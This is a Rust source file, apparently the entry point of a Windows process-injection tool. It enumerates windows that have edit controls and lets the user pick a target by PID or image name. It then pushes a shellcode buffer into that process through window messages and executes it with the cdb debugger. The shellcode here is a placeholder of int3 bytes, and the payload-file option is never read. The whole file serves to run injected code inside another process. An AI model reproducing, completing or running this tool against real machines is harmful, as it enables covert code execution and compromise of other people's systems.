pub mod inject;
pub mod message;
pub mod window_enum;
mod cdb;

use crate::message::send_message;
use crate::window_enum::{GUIWindow, enum_top_level_windows_proc};
use crate::inject::execute_shellcode;

use std::ffi::c_void;
use std::path::{Path, PathBuf};
use clap::{Args, Parser};
use windows::Win32::Foundation::{HWND, LPARAM};
use windows::Win32::UI::WindowsAndMessaging::EnumWindows;

const RAW_DATA: [u8; 8] = [0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC];

#[derive(Args, Debug)]
#[group(required = false, multiple = false)]
struct Target {
    /// Process ID
    #[arg(short, long)]
    pid: Option<u32>,

    /// Image name (e.g. notepad.exe)
    #[arg(short = 'i', long = "image")]
    image_name: Option<String>,
}
#[derive(Parser, Debug)]
#[clap(author, version, about, long_about = None)]
struct Cli {
    #[clap(short, long)]
    list: bool,

    #[command(flatten)]
    target: Option<Target>,
    // Payload File
    #[arg(short, long, value_name = "FILE", requires = "target")]
    payload: Option<PathBuf>,

    #[clap(short, long, value_name = "FILE", requires_all = ["target", "payload"] )]
    cdb_path: Option<PathBuf>,
}

enum FindBy<'a> {
    ProcessId(u32),
    ImageName(&'a String),
}

fn lookup_process(window_list: &[GUIWindow], find_by: FindBy, cdb_path: PathBuf) -> bool {
    let target = window_list.iter().find(|window| match find_by {
        FindBy::ProcessId(id) => window.process_id == id,
        FindBy::ImageName(image_name) => {
            window.process_name.to_lowercase() == image_name.to_lowercase()
        }
    });

    let mut shellcode = Vec::from(RAW_DATA);
    send_message(HWND(target.unwrap().hwnd as *mut c_void), &mut shellcode);

    execute_shellcode(target.unwrap().process_id, &mut shellcode, cdb_path)
}

fn main() {
    unsafe {
        let cli = Cli::parse();
        let mut windows: Vec<GUIWindow> = Vec::new();

        let _ = EnumWindows(
            Some(enum_top_level_windows_proc),
            LPARAM(&mut windows as *mut Vec<GUIWindow> as isize),
        );

        if cli.list {
            println!("Scanning system for visible, standard [Edit] controls...\n");

            for window in windows {
                println!(
                    "Process: {} (PID: {})",
                    window.process_name, window.process_id
                );
                println!("WINDOW TITLE: {}", window.window_title);
                println!("-> HWND: {:#08X}", window.hwnd);
                println!("--------------------------------------------------")
            }
            return;
        }

        let cdb_path = cli.cdb_path.unwrap();

        let process = match &cli.target {
            Some(Target {
                 pid: Some(pid),
                 ..
             }) => lookup_process(&windows, FindBy::ProcessId(*pid), cdb_path),
            Some(Target {
                image_name: Some(name),
                ..
            }) => lookup_process(&windows, FindBy::ImageName(name), cdb_path),
            _ => false,
        };
    }
}
